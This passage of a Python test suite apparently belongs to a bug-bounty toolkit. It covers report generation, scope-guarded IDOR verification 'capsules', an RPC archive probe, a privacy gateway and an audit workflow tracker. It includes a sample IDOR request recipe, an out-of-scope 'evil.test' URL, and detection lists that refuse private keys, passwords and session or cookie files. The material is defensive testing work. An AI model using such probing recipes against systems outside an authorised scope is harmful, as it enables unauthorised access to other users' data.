        self.assertIn("<td>idor</td><td>done</td>", page)

    def test_render_empty_and_list_coverage(self):
        page = dashboard.render({"target": "", "phase": "",
                                 "coverage": [{"area": "xss",
                                               "status": "open"}],
                                 "jobs": [], "findings": [],
                                 "evidence": []})
        self.assertIn("none yet", page)
        self.assertIn("<td>xss</td><td>open</td>", page)

    def test_main_writes_page(self):
        out = self.dir / "dash.html"
        rc, text, _ = run_main(dashboard.main, ["--out", str(out)])
        self.assertEqual(rc, 0)
        self.assertEqual(json.loads(text)["out"], str(out))
        self.assertIn("vulnexgg dashboard", out.read_text())

    def test_serve_handler_over_loopback(self):
        # Drive the real handler class via a one-shot server: patch
        # HTTPServer to capture the handler, then serve one request.
        captured = {}

        class FakeServer:
            def __init__(self, addr, handler):
                captured["addr"] = addr
                captured["handler"] = handler

            def serve_forever(self):
                raise KeyboardInterrupt

        with mock.patch.object(dashboard, "HTTPServer", FakeServer):
            with self.assertRaises(KeyboardInterrupt):
                with contextlib.redirect_stderr(io.StringIO()):
                    dashboard.main(["--serve", "8788"])
        self.assertEqual(captured["addr"], ("127.0.0.1", 8788))
        server = ThreadingHTTPServer(("127.0.0.1", 0),
                                     captured["handler"])
        thread = threading.Thread(target=server.handle_request,
                                  daemon=True)
        thread.start()
        import urllib.request
        with urllib.request.urlopen(
                f"http://127.0.0.1:{server.server_address[1]}/",
                timeout=5) as resp:
            body = resp.read().decode()
        thread.join(timeout=5)
        server.server_close()
        self.assertIn("vulnexgg dashboard", body)


# --------------------------------------------------------------- human report
class HumanReportTests(TmpCase):
    FINDING = {"title": "IDOR on invoice", "target": "example.com",
               "summary": "Account B read account A invoice by id.",
               "impact": "Invoices of other users are readable.",
               "steps": ["Log in as B.", "Request invoice 1."],
               "negative_control": "Invoice 99999 returns 404.",
               "evidence": ["packets.jsonl"],
               "severity_basis": "Program table lists broken access control "
               "with impact on other users records in this band."}

    def test_build_all_languages(self):
        en = human_report.build(self.FINDING, "en")
        self.assertIn("## What happens", en)
        self.assertIn("1. Log in as B.", en)
        self.assertIn("- `packets.jsonl`", en)
        self.assertIn("## Severity basis", en)
        idn = human_report.build(self.FINDING, "id")
        self.assertIn("## Yang terjadi", idn)
        self.assertIn("akun test sendiri", idn)
        zh = human_report.build(self.FINDING, "zh")
        self.assertIn("## 问题描述", zh)
        minimal = human_report.build(
            {"title": "T", "summary": "S.", "impact": "I."})
        self.assertIn("the target", minimal)
        self.assertNotIn("## Evidence", minimal)

    def test_main_stdout_outfile_and_lint_block(self):
        path = self.write_json("f.json", self.FINDING)
        rc, out, err = run_main(human_report.main, [str(path)])
        self.assertEqual(rc, 0)
        self.assertIn("# IDOR on invoice", out)
        self.assertIn('"lint": "clean"', err)
        dest = self.dir / "REPORT.md"
        rc, _, _ = run_main(human_report.main,
                            [str(path), "--lang", "id",
                             "--out", str(dest)])
        self.assertEqual(rc, 0)
        self.assertIn("Dampak", dest.read_text())
        sloppy = self.write_json("sloppy.json", {
            **self.FINDING,
            "summary": "We delve into a robust landscape — notably."})
        rc, out, _ = run_main(human_report.main, [str(sloppy)])
        self.assertEqual(rc, 1)
        self.assertFalse(json.loads(out)["ok"])


# ----------------------------------------------------------------- hunt report
class HuntReportTests(TmpCase):
    def test_read_lines_guards(self):
        (self.dir / "urls.txt").write_text("https://a.test\r\n\n"
                                           "https://b.test\n")
        self.assertEqual(
            hunt_report.read_lines(self.dir / "urls.txt"),
            ["https://a.test", "https://b.test"])
        (self.dir / "cookie.txt").write_text("secret")
        self.assertIsNone(hunt_report.read_lines(self.dir / "cookie.txt"))
        self.assertIsNone(hunt_report.read_lines(self.dir / "missing.txt"))
        with mock.patch.object(Path, "read_text",
                               side_effect=OSError("denied")):
            self.assertIsNone(
                hunt_report.read_lines(self.dir / "urls.txt"))

    def test_build_report_limits_and_empty(self):
        data = {name: None for name, _t, _l in hunt_report.SOURCES}
        data["interesting.txt"] = [f"https://x.test/{i}" for i in range(60)]
        data["urls.txt"] = []
        text = hunt_report.build_report(self.dir, data)
        self.assertIn("Showing 50 of 60 lines", text)
        self.assertIn("_Empty, no findings._", text)
        self.assertIn("| `nuclei.txt` | 0 | missing, skipped |", text)
        empty = hunt_report.build_report(
            self.dir, {n: None for n, _t, _l in hunt_report.SOURCES})
        self.assertIn("No findings in this run", empty)
        self.assertIn("` ` `", hunt_report.code_block(["```evil"]))

    def test_main_paths(self):
        run = self.dir / "run"
        run.mkdir()
        (run / "urls.txt").write_text("https://a.test\n")
        (run / "session.json").write_text("never read")
        rc, out, _ = run_main(hunt_report.main, ["report.py", str(run)])
        self.assertEqual(rc, 0)
        self.assertIn("1 finding/data lines", out)
        self.assertTrue((run / "REPORT.md").is_file())
        nested = self.dir / "deep" / "out.md"
        rc, _, _ = run_main(hunt_report.main,
                            ["report.py", str(run), str(nested)])
        self.assertEqual(rc, 0)
        self.assertTrue(nested.is_file())
        for argv in (["report.py", "-h"],):
            rc, out, _ = run_main(hunt_report.main, argv)
            self.assertEqual((rc, "Usage" in out), (0, True))
        for argv in (["report.py"], ["report.py", "--bogus"],
                     ["report.py", str(self.dir / "missing")],
                     ["report.py", "a", "b", "c"]):
            rc, _, _ = run_main(hunt_report.main, argv)
            self.assertEqual(rc, 2, argv)
        # Unwritable output: parent path is a file.
        blocker = self.dir / "blocker"
        blocker.write_text("x")
        rc, _, err = run_main(hunt_report.main,
                              ["report.py", str(run),
                               str(blocker / "out.md")])
        self.assertEqual(rc, 2)
        self.assertIn("could not write", err)


# ------------------------------------------------------------ foreign benchmark
class ForeignBenchmarkTests(TmpCase):
    CUR = {"date": "2026-12-28",
           "web3": {"primary_recall": 0.9, "label_precision": 0.8,
                    "cases": 10},
           "bitsec": {"recall_at_5": 0.5, "queries": 7,
                      "pool_size": 100}}
    PREV = {"date": "2026-12-21",
            "web3": {"primary_recall": 0.95, "label_precision": 0.8},
            "bitsec": {"recall_at_5": 0.6}}

    def test_compare_and_render(self):
        drops = foreign.compare(
            {**self.CUR, "drops": []}, self.PREV)
        self.assertEqual([d["metric"] for d in drops],
                         ["web3.primary_recall", "bitsec.recall_at_5"])
        self.assertEqual(foreign.compare(self.CUR, None), [])
        same = foreign.compare(self.PREV | {"web3": {
            **self.PREV["web3"], "cases": 1},
            "bitsec": {"recall_at_5": 0.6, "queries": 1}}, self.PREV)
        self.assertEqual(same, [])
        md = foreign.render_md({**self.CUR, "drops": drops})
        self.assertIn("Aha Card proposal was minted", md)
        self.assertIn("0.95 -> 0.9", md)
        md = foreign.render_md({**self.CUR, "drops": []})
        self.assertIn("No drop against", md)

    def test_previous_and_mint_card(self):
        self.assertIsNone(foreign.previous_result(self.dir))
        (self.dir / "2026-12-21.json").write_text(json.dumps(self.PREV))
        (self.dir / "2026-12-28.json").write_text(json.dumps(self.CUR))
        (self.dir / "notes.json").write_text("{}")
        self.assertEqual(foreign.previous_result(self.dir)["date"],
                         "2026-12-28")
        drops = [{"metric": "web3.primary_recall", "before": 1, "now": 0}]
        path = foreign.mint_card(drops, "2026-12-28", out_dir=self.dir)
        card = json.loads(path.read_text())
        self.assertEqual(card["status"], "proposed")
        self.assertIn("web3.primary_recall", card["dedupe_key"])

    def test_run_web3_mocked_subprocess(self):
        def fake_run(cmd, **kw):
            out = Path(cmd[cmd.index("--json") + 1])
            out.write_text(json.dumps({"summary": {
                "primary_recall": 0.9, "label_precision": 0.8,
                "cases": 12}}))
            return subprocess.CompletedProcess(cmd, 0, "", "")

        with mock.patch.object(foreign.subprocess, "run",
                               side_effect=fake_run):
            result = foreign.run_web3()
        self.assertEqual(result["cases"], 12)

        def fail_run(cmd, **kw):
            return subprocess.CompletedProcess(cmd, 1, "", "boom")

        with mock.patch.object(foreign.subprocess, "run",
                               side_effect=fail_run):
            with self.assertRaisesRegex(RuntimeError, "boom"):
                foreign.run_web3()

    def test_run_bitsec_mocked(self):
        fake = mock.Mock()
        fake.bitsec_lofo_eval.return_value = {
            "recall_at_5": 0.5, "queries": 3, "pool": 9}
        with mock.patch.dict(sys.modules, {"dupe_predict": fake}):
            self.assertEqual(foreign.run_bitsec(),
                             {"recall_at_5": 0.5, "queries": 3,
                              "pool_size": 9})

    def test_cmd_run_drop_no_drop_and_failure(self):
        out_dir = self.dir / "bench"
        # previous_result/mint_card bind OUT as a default argument, so
        # point them at the tmp dir explicitly.
        real_previous = foreign.previous_result
        real_mint = foreign.mint_card
        with mock.patch.object(foreign, "OUT", out_dir), \
                mock.patch.object(
                    foreign, "previous_result",
                    side_effect=lambda: real_previous(out_dir)), \
                mock.patch.object(
                    foreign, "mint_card",
                    side_effect=lambda drops, date: real_mint(
                        drops, date, out_dir=out_dir)), \
                mock.patch.object(foreign, "run_web3",
                                  return_value=self.CUR["web3"]), \
                mock.patch.object(foreign, "run_bitsec",
                                  return_value=self.CUR["bitsec"]):
            rc, text, _ = run_main(lambda argv: foreign.cmd_run(), [])
            self.assertEqual(rc, 0)
            self.assertIn("No drop", text)
            # Seed an older, better run, then rerun: drop + card.
            (out_dir / "2026-01-01.json").write_text(json.dumps({
                "date": "2026-01-01",
                "web3": {"primary_recall": 1.0,
                         "label_precision": 1.0},
                "bitsec": {"recall_at_5": 1.0}}))
            # previous_result picks the newest filename; remove today's
            # so the seeded run is the comparison point.
            for p in out_dir.glob("20*.json"):
                if p.name != "2026-01-01.json":
                    p.unlink()
            rc, text, _ = run_main(lambda argv: foreign.cmd_run(), [])
            self.assertEqual(rc, 1)
            self.assertIn("Aha Card proposal", text)
        with mock.patch.object(foreign, "OUT", out_dir), \
                mock.patch.object(foreign, "run_web3",
                                  side_effect=RuntimeError("offline")):
            rc, _, err = run_main(lambda argv: foreign.cmd_run(), [])
            self.assertEqual(rc, 2)
            self.assertIn("could not run", err)
        rc, out, _ = run_main(lambda argv: foreign.cmd_self_test(), [])
        self.assertEqual(rc, 0)
        self.assertIn("PASS", out)


# ------------------------------------------------------------ archive fork probe
class ArchiveForkProbeTests(TmpCase):
    def test_rpc_curl_success_and_retry_exhaustion(self):
        ok = subprocess.CompletedProcess(
            [], 0, b'{"jsonrpc":"2.0","result":"0x10"}', b"")
        with mock.patch.object(afp.shutil, "which", return_value="/bin/curl"), \
                mock.patch.object(afp.subprocess, "run",
                                  return_value=ok) as run:
            reply = afp.rpc("https://rpc.test", "eth_blockNumber", [], 5)
        self.assertEqual(reply["result"], "0x10")
        body = json.loads(run.call_args.kwargs["input"])
        self.assertEqual(body["method"], "eth_blockNumber")
        bad = subprocess.CompletedProcess([], 0, b"not json", b"curl: (6)")
        with mock.patch.object(afp.shutil, "which", return_value="/bin/curl"), \
                mock.patch.object(afp.subprocess, "run",
                                  return_value=bad) as run, \
                mock.patch.object(afp.time, "sleep"):
            reply = afp.rpc("https://rpc.test", "eth_blockNumber", [], 5)
        self.assertEqual(reply["error"]["code"], "transport")
        self.assertIn("curl: (6)", reply["error"]["message"])
        self.assertEqual(run.call_count, 3)

    def test_rpc_urllib_paths(self):
        class Resp:
            def __enter__(self):
                return self

            def __exit__(self, *a):
                return False

            def read(self):
                return b'{"result":"0x1"}'

        with mock.patch.object(afp.shutil, "which", return_value=None), \
                mock.patch.object(afp.urllib.request, "urlopen",
                                  return_value=Resp()):
            self.assertEqual(
                afp.rpc("https://r.test", "eth_blockNumber", [], 5)
                ["result"], "0x1")
        http_err = urllib.error.HTTPError(
            "https://r.test", 403, "forbidden", {},
            io.BytesIO(b'{"error":{"code":-32000,"message":"token"}}'))
        with mock.patch.object(afp.shutil, "which", return_value=None), \
                mock.patch.object(afp.urllib.request, "urlopen",
                                  side_effect=http_err):
            reply = afp.rpc("https://r.test", "eth_call", [], 5)
        self.assertEqual(reply["error"]["message"], "token")
        http_err = urllib.error.HTTPError(
            "https://r.test", 502, "bad", {}, io.BytesIO(b"<html>down"))
        with mock.patch.object(afp.shutil, "which", return_value=None), \
                mock.patch.object(afp.urllib.request, "urlopen",
                                  side_effect=http_err):
            reply = afp.rpc("https://r.test", "eth_call", [], 5)
        self.assertEqual(reply["error"]["code"], "http-502")
        with mock.patch.object(afp.shutil, "which", return_value=None), \
                mock.patch.object(afp.urllib.request, "urlopen",
                                  side_effect=OSError("dns")), \
                mock.patch.object(afp.time, "sleep"):
            reply = afp.rpc("https://r.test", "eth_call", [], 5)
        self.assertEqual(reply["error"]["code"], "transport")
        self.assertIn("dns", reply["error"]["message"])

    def test_probe_verdict_and_summarize(self):
        replies = {
            "eth_blockNumber": {"result": "0x100"},
            "eth_getBalance": {"result": "0xde0b6b3a7640000"},
            "eth_getBlockByNumber": {"result": {"number": "0xe4e1c0",
                                                "hash": "0xabc"}},
            "eth_getCode": {"result": "0x" + "ab" * 80},
            "eth_call": {"result": "0x1234"},
        }
        with mock.patch.object(afp, "rpc",
                               side_effect=lambda u, m, p, t: replies[m]):
            result = afp.probe("https://r.test", 15_000_000, 5)
        self.assertTrue(result["archive"])
        text = afp.summarize(result)
        self.assertIn("archive@15000000: PASS", text)
        self.assertIn("number=0xe4e1c0", text)
        self.assertIn("chars)", text)  # long code truncated
        replies["eth_call"] = {"error": {"code": -32000,
                                         "message": "missing trie node"}}
        with mock.patch.object(afp, "rpc",
                               side_effect=lambda u, m, p, t: replies[m]):
            result = afp.probe("https://r.test", 15_000_000, 5)
        self.assertFalse(result["archive"])
        self.assertIn("ERROR -32000: missing trie node",
                      afp.summarize(result))

    def test_main_json_and_text_exit_codes(self):
        good = {"endpoint": "https://a.test", "block": 5,
                "archive": True, "checks": {}}
        bad = {**good, "endpoint": "https://b.test", "archive": False}
        with mock.patch.object(afp, "probe", side_effect=[good, bad]), \
                mock.patch.object(sys, "argv",
                                  ["prog", "--block", "5",
                                   "--endpoint", "https://a.test",
                                   "--endpoint", "https://b.test"]):
            rc, out, _ = run_main(lambda argv: afp.main(), None)
        self.assertEqual(rc, 0)
        self.assertIn("archive endpoints at block 5: https://a.test", out)
        with mock.patch.object(afp, "probe", return_value=bad), \
                mock.patch.object(sys, "argv",
                                  ["prog", "--json",
                                   "--endpoint", "https://b.test"]):
            rc, out, _ = run_main(lambda argv: afp.main(), None)
        self.assertEqual(rc, 1)
        self.assertFalse(json.loads(out)[0]["archive"])


# ------------------------------------------------------------------ attack path
class AttackPathTests(TmpCase):
    def test_labels_and_weakest_link(self):
        backed = attack_path.label_path([
            {"step": "read invoice",
             "evidence": [{"kind": "packet", "ref": "step-3"}]},
            {"step": "control 404",
             "evidence": [{"kind": "negative-control", "ref": "step-4"}]}])
        self.assertEqual(backed["label"], "evidence-backed")
        self.assertEqual(backed["weakest_links"], [])
        mixed = attack_path.label_path([
            {"step": "guess admin", "evidence": []},
            {"step": "no ref", "evidence": [{"kind": "fact", "ref": " "}]},
            {"step": "odd kind",
             "evidence": [{"kind": "vibes", "ref": "x"}]}])
        self.assertEqual(mixed["label"], "possible")
        self.assertEqual(mixed["weakest_links"],
                         ["guess admin", "no ref", "odd kind"])
        self.assertEqual(attack_path.label_step({})["label"], "possible")
        self.assertFalse(attack_path.label_path([])["ok"])

    def test_cli(self):
        path = self.write_json("path.json", [
            {"step": "s", "evidence": [{"kind": "fact", "ref": "f1"}]}])
        rc, out, _ = run_main(attack_path.main, [str(path)])
        self.assertEqual((rc, json.loads(out)["label"]),
                         (0, "evidence-backed"))
        path.write_text("[]")
        rc, out, _ = run_main(attack_path.main, [str(path)])
        self.assertEqual(rc, 1)


# -------------------------------------------------------------- privacy gateway
class PrivacyGatewayTests(TmpCase):
    def test_tokenize_rehydrate_roundtrip(self):
        gw = privacy.PrivacyGateway()
        result = gw.tokenize(
            "mail jesse@example.org from 10.0.0.7 via api.example.org "
            "and example.com stays, key sk-abcdefghijklmnop1234, "
            "Authorization Bearer abcdefghijklmnop")
        self.assertTrue(result["ok"], result)
        text = result["text"]
        self.assertNotIn("jesse@example.org", text)
        self.assertNotIn("10.0.0.7", text)
        self.assertIn("example.com stays", text)
        self.assertIn("<email-1>", text)
        # Same value reuses its token; numbering is per kind.
        again = gw.tokenize("jesse@example.org again")
        self.assertIn("<email-1>", again["text"])
        restored = gw.rehydrate(text)
        self.assertIn("jesse@example.org", restored)
        self.assertIn("api.example.org", restored)

    def test_fail_closed_on_leak_shapes(self):
        for text in ("-----BEGIN PRIVATE KEY----- abc",
                     "hash " + "a" * 64,
                     "password: hunter2"):
            result = privacy.tokenize_text(text)
            self.assertFalse(result["ok"], text)
            self.assertNotIn("mapping", result)

    def test_save_load_mode_600(self):
        gw = privacy.PrivacyGateway()
        gw.tokenize("host api.example.org")
        path = self.dir / "map.json"
        saved = gw.save(path)
        self.assertEqual(saved["tokens"], 1)
        self.assertEqual(stat.S_IMODE(path.stat().st_mode), 0o600)
        loaded = privacy.PrivacyGateway.load(path)
        self.assertEqual(loaded.rehydrate("<host-1>"), "api.example.org")

    def test_cli_tokenize_rehydrate_and_refusal(self):
        map_path = str(self.dir / "map.json")
        with mock.patch.object(sys, "stdin",
                               io.StringIO("ping api.example.org\n")):
            rc, out, _ = run_main(privacy.main, ["--map", map_path])
        self.assertEqual(rc, 0)
        self.assertIn("<host-1>", out)
        with mock.patch.object(sys, "stdin", io.StringIO(out)):
            rc, out, _ = run_main(privacy.main,
                                  ["--map", map_path, "--rehydrate"])
        self.assertIn("api.example.org", out)
        with mock.patch.object(sys, "stdin",
                               io.StringIO("secret = abc123\n")):
            rc, out, _ = run_main(privacy.main, [])
        self.assertEqual(rc, 1)
        self.assertFalse(json.loads(out)["ok"])


# ------------------------------------------------------------------ ai slop lint
class AiSlopLintTests(TmpCase):
    def test_each_rule_fires(self):
        text = "\n".join([
            "In today's world, we delve into this.",
            "It is not just a bug, but a feature.",
            "A claim — with an em dash.",
            "- **Impact:** bold label here",
            "Hope this helps, feel free to ask.",
            "fast, cheap, and good; red, white, and blue.",
            "Plain closing line that stands alone.",
        ])
        rules = {f["rule"] for f in ai_slop_lint.lint(text)}
        self.assertTrue({"staged-opener", "not-x-but-y", "em-dash",
                         "bold-label", "chatbot-residue",
                         "stock-word:delve", "forced-triads"} <= rules,
                        rules)

    def test_code_fences_ignored_and_clean_text(self):
        text = "Run this:\n```\ndelve — not just x, but y\n```\n" \
               "Then read the output line by line.\n" \
               "The invoice id is the only input that changes.\n" \
               "Account B gets account A invoice in the response body, " \
               "with the owner name and total visible.\n"
        self.assertEqual(ai_slop_lint.lint(text), [])

    def test_main_json_text_and_clean(self):
        path = self.dir / "r.md"
        path.write_text("We leverage a robust tapestry.\n")
        rc, out, _ = run_main(ai_slop_lint.main, [str(path), "--json"])
        self.assertEqual(rc, 1)
        self.assertFalse(json.loads(out)["ok"])
        rc, out, _ = run_main(ai_slop_lint.main, [str(path)])
        self.assertIn("stock-word:leverage", out)
        path.write_text("Plain sentence one.\nPlain sentence two.\n"
                        "Plain sentence three.\n")
        rc, out, _ = run_main(ai_slop_lint.main, [str(path)])
        self.assertEqual(rc, 0)
        self.assertIn("clean", out)


# --------------------------------------------------------------- knowledge rag
class KnowledgeRagTests(TmpCase):
    def build_fixture(self):
        root = self.dir / "repo"
        for name, body in (
                ("idor-invoice", "idor invoice download other user "
                                 "account object reference"),
                ("vault-accounting", "vault share accounting desync "
                                     "lending collateral"),
                ("xss-reflect", "reflected xss parameter escaping")):
            skill = root / "skills" / name
            skill.mkdir(parents=True)
            (skill / "SKILL.md").write_text(f"# {name}\n{body}\n")
        dupe = root / "dupe-index"
        dupe.mkdir()
        (dupe / "rows.json").write_text(json.dumps([
            {"title": "Old invoice report", "body": "invoice"},
            {"title": "", "body": "skipped, no title"},
            "not a dict"]))
        (dupe / "broken.json").write_text("{nope")
        return root

    def test_tokens_build_query(self):
        self.assertEqual(rag.tokens("The IDOR and the invoice"),
                         ["idor", "invoice"])
        index = rag.build(self.build_fixture())
        self.assertEqual(index["count"], 4)  # 3 skills + 1 finding
        hits = rag.query(index, "idor invoice download")
        self.assertEqual(hits[0]["title"], "idor-invoice")
        self.assertGreater(hits[0]["score"], 0)
        self.assertEqual(rag.query(index, "zzzzqqqq"), [])
        self.assertEqual(len(rag.query(index, "idor", top=1)), 1)

    def test_build_empty_root(self):
        index = rag.build(self.dir / "empty")
        self.assertEqual(index["count"], 0)
        self.assertEqual(rag.query(index, "idor"), [])

    def test_cli_build_query(self):
        root = self.build_fixture()
        index_path = self.dir / "index.json"
        rc, out, _ = run_main(rag.main, ["build", "--root", str(root),
                                         "--index", str(index_path)])
        self.assertEqual(json.loads(out)["docs"], 4)
        rc, out, _ = run_main(rag.main, ["query", "vault accounting",
                                         "--index", str(index_path),
                                         "--top", "2"])
        hits = json.loads(out)
        self.assertEqual(hits[0]["title"], "vault-accounting")


# --------------------------------------------------------------- proof capsule
class ProofCapsuleTests(TmpCase):
    RECIPE = {"oracle": "status_diff",
              "exploit": {"method": "GET",
                          "url": "https://api.example.com/invoices/1"},
              "control": {"method": "GET",
                          "url": "https://api.example.com/invoices/99999"},
              "expect": {"exploit_status": 200,
                         "control_status_in": [404]}}

    def fake_fetch(self, exploit_status=200, control_status=404,
                   exploit_body="invoice", control_body="missing"):
        def fetch(req, scope, approve_mutating=False, timeout=10):
            if req["url"].endswith("/1"):
                return {"status": exploit_status, "body": exploit_body}
            return {"status": control_status, "body": control_body}
        return fetch

    def test_oracles(self):
        self.assertTrue(capsule.oracle_status_diff(
            {"status": 200}, {"status": 403}))
        self.assertFalse(capsule.oracle_status_diff(
            {"status": 200}, {"status": 200}))
        self.assertTrue(capsule.oracle_status_diff(
            {"status": 201}, {"status": 418},
            {"exploit_status": 201, "control_status_in": [418]}))
        self.assertTrue(capsule.oracle_body_marker(
            {"body": "a SECRET b"}, {"body": "none"},
            {"marker": "SECRET"}))
        self.assertFalse(capsule.oracle_body_marker(
            {"body": "SECRET"}, {"body": "SECRET too"},
            {"marker": "SECRET"}))
        self.assertFalse(capsule.oracle_body_marker(
            {"body": "x"}, {"body": "y"}, {}))

    def test_fetch_scope_mutating_and_headers(self):
        scope_file = self.scope()
        from scopeguard import Scope
        scope = Scope.from_file(scope_file)
        with self.assertRaisesRegex(ValueError, "out of scope"):
            capsule._fetch({"url": "https://evil.test/x"}, scope)
        with self.assertRaisesRegex(ValueError, "mutating"):
            capsule._fetch(
                {"method": "POST",
                 "url": "https://api.example.com/invoices/1"}, scope)
        seen = {}

        class Resp:
            status = 200

            def __enter__(self):
                return self

            def __exit__(self, *a):
                return False

            def read(self, n):
                return b"ok body"

        def fake_open(request, timeout=10):
            seen["headers"] = dict(request.header_items())
            return Resp()

        with mock.patch.object(capsule.urllib.request, "urlopen",
                               side_effect=fake_open):
            result = capsule._fetch(
                {"method": "POST",
                 "url": "https://api.example.com/invoices/1",
                 "headers": {"Cookie": "s=1", "Authorization": "Bearer x",
                             "X-Test": "1"}},
                scope, approve_mutating=True)
        self.assertEqual(result, {"status": 200, "body": "ok body"})
        lowered = {k.lower() for k in seen["headers"]}
        self.assertNotIn("cookie", lowered)
        self.assertNotIn("authorization", lowered)
        self.assertIn("x-test", lowered)
        err = urllib.error.HTTPError("u", 404, "nf", {},
                                     io.BytesIO(b"missing"))
        with mock.patch.object(capsule.urllib.request, "urlopen",
                               side_effect=err):
            result = capsule._fetch(
                {"url": "https://api.example.com/invoices/9"}, scope)
        self.assertEqual(result["status"], 404)

    def test_oracle_verify_runs_and_unknown(self):
        scope_file = self.scope()
        with mock.patch.object(capsule, "_fetch",
                               side_effect=self.fake_fetch()):
            verdict = capsule.oracle_verify(self.RECIPE, scope_file)
        self.assertTrue(verdict["verified"])
        self.assertEqual(verdict["successes"], 2)
        self.assertEqual(len(verdict["observations"]), 2)
        with mock.patch.object(capsule, "_fetch",
                               side_effect=self.fake_fetch(500)):
            verdict = capsule.oracle_verify(self.RECIPE, scope_file,
                                            runs=1)
        self.assertFalse(verdict["verified"])
        bad = capsule.oracle_verify({"oracle": "vibes"}, scope_file)
        self.assertFalse(bad["ok"])
        self.assertIn("unknown oracle", bad["reason"])

    def test_build_and_replay_capsule(self):
        scope_file = self.scope()
        evidence = self.dir / "evidence.txt"
        evidence.write_text("packet step 3")
        finding = {"title": "IDOR", "target": "api.example.com",
                   "impact": "read invoices", "evidence": [str(evidence)],
                   "session": "must not be copied"}
        out = self.dir / "capsule.json"
        with mock.patch.object(capsule, "_fetch",
                               side_effect=self.fake_fetch()):
            built = capsule.build_capsule(finding, self.RECIPE,
                                          scope_file, out)
            self.assertTrue(built["verified"])
            replay = capsule.replay_capsule(out, scope_file)
        self.assertTrue(replay["ok"])
        self.assertTrue(replay["original_verified"])
        doc = json.loads(out.read_text())
        self.assertNotIn("session", doc["finding"])
        self.assertEqual(
            doc["evidence_sha256"][str(evidence)],
            hashlib.sha256(b"packet step 3").hexdigest())
        doc["finding"]["title"] = "tampered"
        out.write_text(json.dumps(doc))
        refused = capsule.replay_capsule(out, scope_file)
        self.assertFalse(refused["ok"])
        self.assertIn("tampered", refused["reason"])

    def test_evidence_hashes_refuse_session_files(self):
        with self.assertRaisesRegex(ValueError, "evidence refused"):
            capsule._evidence_hashes(
                {"evidence": ["session.json"]}, self.dir)
        rel = self.dir / "note.txt"
        rel.write_text("hi")
        hashes = capsule._evidence_hashes({"evidence": ["note.txt"]},
                                          self.dir)
        self.assertEqual(len(hashes["note.txt"]), 64)

    def test_cli_verify_build_replay_and_error(self):
        scope_file = self.scope()
        recipe = self.write_json("recipe.json", self.RECIPE)
        finding = self.write_json("finding.json",
                                  {"title": "IDOR", "impact": "x"})
        out = self.dir / "capsule.json"
        with mock.patch.object(capsule, "_fetch",
                               side_effect=self.fake_fetch()):
            rc, text, _ = run_main(capsule.main, [
                "verify", str(recipe), "--scope", str(scope_file)])
            self.assertEqual(rc, 0)
            rc, text, _ = run_main(capsule.main, [
                "build", str(finding), str(recipe),
                "--scope", str(scope_file), "--out", str(out)])
            self.assertEqual(rc, 0)
            rc, text, _ = run_main(capsule.main, [
                "replay", str(out), "--scope", str(scope_file)])
            self.assertEqual(rc, 0)
            self.assertTrue(json.loads(text)["verified"])
        rc, text, _ = run_main(capsule.main, [
            "verify", str(self.dir / "missing.json"),
            "--scope", str(scope_file)])
        self.assertEqual(rc, 2)
        self.assertFalse(json.loads(text)["ok"])
        with mock.patch.object(capsule, "_fetch",
                               side_effect=self.fake_fetch(500)):
            rc, _, _ = run_main(capsule.main, [
                "verify", str(recipe), "--scope", str(scope_file)])
        self.assertEqual(rc, 1)


# ----------------------------------------------------------------- whitebox run
class WhiteboxRunTests(TmpCase):
    def make_run(self):
        run = whitebox.init_run("repo", ["idor", "xss"])["run"]
        whitebox.add_recon(run, "routes listed")
        unit = whitebox.add_routing_unit(run, "invoices")["routing_unit"]
        return run, unit

    def test_init_recon_routing_dedupe(self):
        run, unit = self.make_run()
        self.assertEqual(run["phase"], "recon")
        again = whitebox.add_recon(run, "routes listed")
        self.assertEqual(len(run["recon_items"]), 1)
        self.assertEqual(again["recon_item"]["status"], "open")
        whitebox.add_routing_unit(run, "invoices")
        self.assertEqual(len(run["routing_units"]), 1)
        bare = whitebox.init_run("repo")["run"]
        refused = whitebox.add_routing_unit(bare, "unit")
        self.assertFalse(refused["ok"])
        custom = whitebox.add_routing_unit(bare, "unit", ["formal"])
        self.assertTrue(custom["ok"])
        self.assertEqual(unit["experts"], ["idor", "xss"])

    def test_scenario_validation_and_coverage_holes(self):
        run, unit = self.make_run()
        self.assertFalse(whitebox.add_scenario(
            run, "nope", "idor", "t")["ok"])
        self.assertFalse(whitebox.add_scenario(
            run, unit["id"], "formal", "t")["ok"])
        self.assertFalse(whitebox.add_scenario(
            run, unit["id"], "idor", "  ")["ok"])
        whitebox.add_scenario(run, unit["id"], "idor", "read other invoice")
        skipped = whitebox.add_scenario(
            run, unit["id"], "xss", "", skip_reason="no reflected surface")
        self.assertEqual(skipped["scenario"]["status"], "skipped")
        coverage = whitebox.coverage_decisions(run)
        self.assertTrue(coverage["ok"])
        self.assertEqual(coverage["hole_count"], 0)
        run2, unit2 = self.make_run()
        coverage = whitebox.coverage_decisions(run2)
        self.assertFalse(coverage["ok"])
        self.assertEqual(coverage["hole_count"], 2)

    def test_results_candidates_triage(self):
        run, unit = self.make_run()
        scen = whitebox.add_scenario(
            run, unit["id"], "idor", "t")["scenario"]
        self.assertFalse(whitebox.record_result(run, "nope", "clean")["ok"])
        self.assertFalse(whitebox.record_result(
            run, scen["id"], "maybe")["ok"])
        result = whitebox.record_result(run, scen["id"], "candidate",
                                        note="200 for other user")
        self.assertTrue(result["ok"])
        self.assertEqual(run["scenarios"][0]["status"], "candidate")
        candidate = run["candidates"][0]
        self.assertEqual(candidate["status"], "awaiting-triage")
        self.assertFalse(whitebox.triage_candidate(
            run, "nope", "finding")["ok"])
        self.assertFalse(whitebox.triage_candidate(
            run, candidate["id"], "shrug")["ok"])
        triaged = whitebox.triage_candidate(run, candidate["id"],
                                            "finding", note="real")
        self.assertTrue(triaged["ok"])
        self.assertEqual(run["candidates"][0]["status"], "finding")

    def test_advance_gates_each_phase(self):
        run, unit = self.make_run()
        self.assertEqual(whitebox.advance(run, "owner")["phase"],
                         "routing")
        self.assertEqual(whitebox.advance(run)["phase"], "scenarios")
        blocked = whitebox.advance(run)
        self.assertFalse(blocked["ok"])
        self.assertIn("coverage holes", blocked["reason"])
        scen = whitebox.add_scenario(run, unit["id"], "idor", "t")["scenario"]
        whitebox.add_scenario(run, unit["id"], "xss", "",
                              skip_reason="none")
        self.assertEqual(whitebox.advance(run)["phase"], "results")
        blocked = whitebox.advance(run)
        self.assertIn("still pending", blocked["reason"])
        whitebox.record_result(run, scen["id"], "candidate", note="hit")
        self.assertEqual(whitebox.advance(run)["phase"], "candidates")
        blocked = whitebox.advance(run)
        self.assertIn("awaiting triage", blocked["reason"])
        whitebox.triage_candidate(run, run["candidates"][0]["id"],
                                  "rejected")
